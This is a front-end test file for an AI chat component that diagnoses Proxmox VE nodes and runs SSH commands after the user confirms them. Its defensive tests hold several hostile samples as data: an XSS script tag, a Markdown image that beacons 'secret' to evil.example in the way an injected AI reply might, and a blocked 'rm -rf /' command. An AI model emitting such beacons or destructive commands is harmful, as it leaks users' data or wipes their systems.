import React from "react";
import { renderToStaticMarkup } from "react-dom/server";
import { describe, expect, it } from "vitest";
import {
  AiPveMarkdownContent,
  AiPveToolHistory,
  describeAiPveConfirmResult,
  initialAiPveMessages,
  isAiPveConfirmExecuted,
  isAiPveConfirmNotExecuted,
  isAiPveLogNearBottom,
  sanitizeAiPveContent,
  shouldSubmitAiPveInput,
} from "./AiPveChat";
import zh from "../../locales/zh-TW/components.json";

describe("sanitizeAiPveContent", () => {
  it("removes internal model markers from visible messages", () => {
    expect(sanitizeAiPveContent("<think>分析中</think>節點正常<|endoftext|>")).toBe("節點正常");
    expect(sanitizeAiPveContent(null)).toBe("");
  });

  it("strips only the leaked tool-call payload and keeps later content", () => {
    const out = sanitizeAiPveContent(
      '<|tool_call>call:get_nodes{"a":1}\n## 診斷結論\n正常\n```json\n{"vmid":100}\n```',
    );
    expect(out).toContain("## 診斷結論");
    expect(out).toContain('{"vmid":100}');
    expect(out).not.toContain("get_nodes");
  });

  it("strips pretty-printed nested tool-call args with braces inside strings", () => {
    const out = sanitizeAiPveContent(
      '前言\n<|tool_call>call:run{\n  "args": {"cmd": "echo }"},\n  "n": 2\n}\n結論 {x}',
    );
    expect(out).toBe("前言\n\n結論 {x}");
  });

  it("drops a truncated tool call that never closes", () => {
    expect(sanitizeAiPveContent('節點正常<|tool_call>call:get_nodes{"node":')).toBe("節點正常");
  });

  it("keeps text between two unterminated tool calls and drops both calls", () => {
    const input = `< |tool_call>call:get_nodes{}
結論一
< |tool_call>call:get_storage{"node":"pve1"}
結論二`;
    const out = sanitizeAiPveContent(input);
    expect(out).toBe(`結論一

結論二`);
    expect(out).not.toContain("get_nodes");
    expect(out).not.toContain("get_storage");
  });

  it("removes a paired tool-call block without touching surrounding text", () => {
    expect(sanitizeAiPveContent('前言<tool_call>{"name":"get_nodes"}</tool_call>結論')).toBe("前言結論");
    expect(sanitizeAiPveContent('前言< |tool_call>{"name":"get_nodes"}< |/tool_call|>結論')).toBe("前言結論");
  });

  it("renders assistant Markdown instead of showing formatting markers", () => {
    const html = renderToStaticMarkup(
      React.createElement(AiPveMarkdownContent, { content: "**CPU 使用率**\n\n- 85%" }),
    );

    expect(html).toContain("<strong>CPU 使用率</strong>");
    expect(html).toContain("<li>85%</li>");
    expect(html).not.toContain("**CPU 使用率**");
  });

  it("sanitizes raw HTML in assistant Markdown", () => {
    const html = renderToStaticMarkup(
      React.createElement(AiPveMarkdownContent, {
        content: '<script>alert("xss")</script>\n\n**安全**',
      }),
    );

    expect(html).not.toContain("<script");
    expect(html).toContain("<strong>安全</strong>");
  });

  it("never renders images, so an injected reply cannot beacon data out", () => {
    const html = renderToStaticMarkup(
      React.createElement(AiPveMarkdownContent, {
        content: "診斷完成 ![x](https://evil.example/?d=secret)",
      }),
    );

    expect(html).not.toContain("<img");
    expect(html).not.toContain("evil.example");
    expect(html).toContain("診斷完成");
  });
});

describe("SSH confirmation result description", () => {
  const t = (key, options) => `${key}:${JSON.stringify(options ?? {})}`;

  it("treats only results with an exit code or output as executed", () => {
    expect(isAiPveConfirmExecuted({ exit_code: 0 })).toBe(true);
    expect(isAiPveConfirmExecuted({ exit_code: null, stdout: "load 0.1" })).toBe(true);
    expect(isAiPveConfirmExecuted({ exit_code: null })).toBe(false);
    expect(isAiPveConfirmNotExecuted({ exit_code: null, error: "token 無效" })).toBe(true);
    expect(isAiPveConfirmNotExecuted({ exit_code: 0, error: "逾時" })).toBe(false);
    expect(isAiPveConfirmNotExecuted({ exit_code: null, blocked: true, block_reason: "黑名單" })).toBe(false);
  });

  it("describes executed, blocked and not-executed results differently", () => {
    expect(describeAiPveConfirmResult(
      { command: "uptime", exit_code: 0, stdout: "load 0.1" }, t, "fallback",
    )).toContain("AiPveChat.commandExecuted");
    expect(describeAiPveConfirmResult(
      { command: "rm -rf /", exit_code: null, blocked: true, block_reason: "黑名單" }, t, "fallback",
    )).toContain("AiPveChat.commandBlocked");
    expect(describeAiPveConfirmResult(
      { command: "", exit_code: null, error: "token 無效" }, t, "fallback",
    )).toContain("AiPveChat.commandNotExecuted");
  });
});

describe("composer keyboard behavior", () => {
  it("sends with Enter and preserves Shift+Enter for multiline drafts", () => {
    expect(shouldSubmitAiPveInput({ key: "Enter" })).toBe(true);
    expect(shouldSubmitAiPveInput({ key: "Enter", shiftKey: true })).toBe(false);
    expect(shouldSubmitAiPveInput({ key: "a" })).toBe(false);
  });

  it("does not send while confirming Chinese or Japanese composition", () => {
    expect(shouldSubmitAiPveInput({ key: "Enter" }, true)).toBe(false);
    expect(shouldSubmitAiPveInput({ key: "Enter", nativeEvent: { isComposing: true } })).toBe(false);
    // Some browsers report composition as ended on the confirming Enter.
    expect(shouldSubmitAiPveInput({ key: "Enter", nativeEvent: { keyCode: 229 } })).toBe(false);
  });

  it("ignores held Enter and modified shortcuts", () => {
    for (const modifier of ["repeat", "ctrlKey", "altKey", "metaKey"]) {
      expect(shouldSubmitAiPveInput({ key: "Enter", [modifier]: true })).toBe(false);
    }
  });
});

describe("chat reading position", () => {
  it("follows short conversations and fractional positions near the bottom", () => {
    expect(isAiPveLogNearBottom({ scrollTop: 0, scrollHeight: 200, clientHeight: 400 })).toBe(true);
    expect(isAiPveLogNearBottom({ scrollTop: 599.5, scrollHeight: 1000, clientHeight: 400 })).toBe(true);
  });

  it("stops following when the reader scrolls up into older messages", () => {
    expect(isAiPveLogNearBottom({ scrollTop: 300, scrollHeight: 1000, clientHeight: 400 })).toBe(false);
  });
});

describe("tool activity disclosure", () => {
  const t = (key, options) => (zh[key] ?? key).replace("{{count}}", String(options?.count));

  it("starts collapsed and shows readable actions and targets without raw results", () => {
    const html = renderToStaticMarkup(React.createElement(AiPveToolHistory, {
      t,
      tools: [
        { name: "get_nodes", args: { node: "pve2" } },
        { name: "ssh_exec", args: { vmid: 101, command: "private-command" }, result: { confirm_token: "private-token", error: "private-error" } },
      ],
    }));
    /* 共用 Disclosure：收合列是按鈕，預設收起（內容掛著但 inert） */
    expect(html).toMatch(/<button[^>]*aria-expanded="false"/);
    expect(html).toMatch(/<div[^>]*\binert=""/);
    expect(html).toContain("查詢紀錄（2）");
    expect(html).toContain("查詢節點狀態");
    expect(html).toContain("pve2");
    expect(html).toContain("遠端指令");
    expect(html).toContain("VMID 101");
    expect(html).not.toContain("get_nodes");
    expect(html).not.toContain("private-");
  });

  it("omits empty activity and handles new tool names without leaking them", () => {
    expect(renderToStaticMarkup(React.createElement(AiPveToolHistory, { tools: [], t }))).toBe("");
    const html = renderToStaticMarkup(React.createElement(AiPveToolHistory, { tools: [{ name: "future_internal_tool" }], t }));
    expect(html).toContain("系統查詢");
    expect(html).not.toContain("future_internal_tool");
  });
});

describe("initialAiPveMessages", () => {
  it("skips the greeting when the user already asked something", () => {
    // 首頁是先在輸入列打字才展開對話，再自我介紹一次只是白佔一格
    expect(initialAiPveMessages("節點 pve2 為什麼離線？", "我是助手")).toEqual([]);
    expect(initialAiPveMessages("  1  ", "我是助手")).toEqual([]);
  });

  it("keeps the greeting when the conversation starts empty", () => {
    expect(initialAiPveMessages("", "我是助手")).toEqual([
      { role: "assistant", content: "我是助手" },
    ]);
    expect(initialAiPveMessages(null, "我是助手")).toHaveLength(1);
  });
});
